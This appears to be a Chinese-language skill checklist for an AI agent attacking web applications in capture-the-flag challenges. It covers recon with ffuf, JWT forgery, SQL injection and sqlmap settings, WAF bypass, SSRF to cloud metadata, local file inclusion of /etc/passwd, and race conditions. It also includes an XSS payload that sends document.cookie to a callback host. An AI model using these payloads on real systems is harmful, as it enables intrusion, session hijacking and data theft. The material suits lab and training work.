# Web Security Skill Checklist（Web 触发器 + Top 6 检查清单）

**触发器**：目标为 HTTP(S) 应用（题面含 URL/登录/接口/前端页面）。优先工具：`http_client`（`session_name` 分罐，默认不跟随重定向）、`browser_inspect`（JS/DOM/Bot）、`callback_listener`（盲打回连）、`python_exec`（盲注二分/JWT/并发竞争）、`bash_exec`（`ffuf`/`sqlmap` 限速参数）、`query_ledger`/`search_docs`（先查账本与手册）。

**Top 6 高命中检查清单**
1. **测绘与指纹**：GET `/` 记 `Server`/`X-Powered-By`/`Set-Cookie`/框架特征；`bash_exec` 下 JS 后 `grep -oE '"/[a-zA-Z0-9_/.-]+"'` 挖接口；目录枚举交给 `ffuf -w /app/wordlists/common_web.txt -maxtime 25 -t 20`；每个端点立黑板 `target`（`surface_type=http_route`）。
2. **鉴权 / 会话 / 越权**：每角色一个 `session_name` 罐（`user`/`admin`），所有路由 × 所有角色罐交叉重放测 IDOR；`python_exec`+pyjwt 免验解码后依次试 `alg=none`、RS256→HS256、`kid` 路径、弱密钥表。
3. **SQLi 与 WAF 绕过**：`'`/`' OR 1=1--`/`' AND SLEEP(3)--` 判 oracle；**盲注一律 `python_exec` 按 ASCII 二分脚本提取**（禁手猜，`save_name` 复用）；快检用 `sqlmap --batch --threads=3 --timeout=8 --retries=1 --level=2 --risk=1 --technique=BEU`；WAF 拦关键字按序换：URL/双重编码 → 大小写 → `/**/` → HPP → chunked。
4. **SSTI / SSRF / XXE / 反序列化 / 上传 / LFI**：`{{7*7}}` 定模板引擎；SSRF 探测 `127.0.0.1:<port>`/`169.254.169.254`/`file://`/`gopher://`；**盲 SSRF/XXE/盲 XSS 一律先 `callback_listener start` → 注入回调 URL → `poll` 实证**；反序列化按报错定栈（Java/PHP/Python/.NET）后 `python_exec` 造 payload；上传走后缀/Content-Type/魔数绕过；LFI 试 `../../../../etc/passwd` 及编码变体。
5. **并发竞争与业务逻辑**：`python_exec` 并发请求（httpx AsyncClient / 多线程）打双花/限购/TOCTOU/改价改量，脚本 `save_name` 沉淀。
6. **XSS 与 Bot**：存储/反射 XSS 用 `browser_inspect navigate` + `js_expr`（`document.cookie`）或 Console 确认；管理员 Bot 场景 `callback_listener` 收 `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))` 回连，拿到 Cookie 后换 `http_client` 罐复用。

**节奏**：`PARTIAL FLAG ACCEPTED` → 回黑板目标清单继续（子域/其他角色/管理面板各藏 Flag）。**按需查手册**：`search_docs(query="web_patterns ...")` 拉 WAF 绕过、ffuf/sqlmap 规范、注入族细节。
